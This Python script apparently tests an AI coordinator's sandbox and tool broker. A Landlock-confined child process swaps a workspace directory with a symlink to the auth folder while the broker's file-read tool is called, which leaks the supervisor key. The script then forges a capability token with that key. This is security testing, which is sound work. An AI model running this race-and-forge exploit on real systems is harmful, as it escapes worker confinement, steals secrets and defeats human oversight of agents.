"""DUET-042c: physical version. The swapping process is a real child confined by
the project's own LinuxLandlockController to the sandbox. Negative control: the
child cannot read the coordinator files directly. Then the parent broker serves
workspace_read_file while the child swaps. Usage: TREE OUT.json [calls]"""
import json, os, subprocess, sys, tempfile, time
from pathlib import Path
tree, out = sys.argv[1], sys.argv[2]
calls = int(sys.argv[3]) if len(sys.argv) > 3 else 1500
sys.path.insert(0, os.path.join(tree, "src"))
from ai_coordinator.storage import Store
from ai_coordinator.fs_sandbox import LinuxLandlockController as L
from ai_coordinator.tool_broker import CapabilityTokenManager
base = Path(tempfile.mkdtemp(prefix="s42c_"))
coord = base / "coord"; proj = base / "proj"; sbox = base / "sbox"
for d in (coord, proj, sbox): d.mkdir()
store = Store(root=coord)
key_path = coord / "auth" / "supervisor.key"
(sbox / "w").mkdir(); (sbox / "w" / "x").write_text("WORKER")
pre = L.get_preexec_fn(sbox, [])
res = {"tree": tree}
ctrl = subprocess.run([sys.executable, "-I", "-c", f"print(open({str(key_path)!r}).read())"],
                      preexec_fn=pre, capture_output=True, text=True)
res["negative_control_direct_read"] = {"rc": ctrl.returncode, "stderr_tail": ctrl.stderr.strip().splitlines()[-1:] }
# child: swap sbox/w with a symlink to coord/auth, forever
child_code = f"""
import os, time
sb={str(sbox)!r}; real=os.path.join(sb,'w'); hold=os.path.join(sb,'w_hold'); tgt={str(coord / 'auth')!r}
end=time.time()+60
while time.time()<end:
    try:
        os.rename(real,hold); os.symlink(tgt,real); os.unlink(real); os.rename(hold,real)
    except OSError as e:
        pass
"""
child = subprocess.Popen([sys.executable, "-I", "-c", child_code], preexec_fn=pre)
time.sleep(0.3)
broker = store.tool_broker
tok = broker.token_manager.issue_token(task_id="t", run_id="r", worker_pid=os.getpid(), project_root=proj,
                                       allowed_tools=["workspace_read_file"], max_calls=100_000, ttl_seconds=600)
stolen = None; leaks = 0; ok = 0; errs = {}
t0 = time.time()
for i in range(calls):
    try:
        r = broker.execute(tok, "workspace_read_file", {"path": "w/supervisor.key"}, caller_pid=os.getpid(), sandbox_root=sbox)
        c = r.get("result", r).get("content") if isinstance(r.get("result", r), dict) else None
        if c is None: c = json.dumps(r)
        if store.supervisor_key in c:
            leaks += 1; stolen = store.supervisor_key
        else:
            ok += 1
    except Exception as e:
        errs[type(e).__name__] = errs.get(type(e).__name__, 0) + 1
child.kill(); child.wait()
res.update({"calls": calls, "key_leaks": leaks, "other_success": ok, "errors": errs, "seconds": round(time.time() - t0, 2),
            "child_confined_by_landlock": res["negative_control_direct_read"]["rc"] != 0})
# with the stolen key, can a worker mint a token the broker accepts?
if stolen:
    forged_mgr = CapabilityTokenManager(stolen)
    forged = forged_mgr.issue_token(task_id="t", run_id="r", worker_pid=os.getpid(), project_root=proj,
                                    allowed_tools=["workspace_read_file", "workspace_list_dir"], max_calls=5, ttl_seconds=60)
    try:
        broker.execute(forged, "workspace_list_dir", {"subpath": "."}, caller_pid=os.getpid(), sandbox_root=sbox)
        res["forged_token_accepted"] = True
    except Exception as e:
        res["forged_token_accepted"] = False; res["forged_token_error"] = type(e).__name__ + ": " + str(e)[:120]
Path(out).write_text(json.dumps(res, indent=1))
print(json.dumps(res, indent=1))
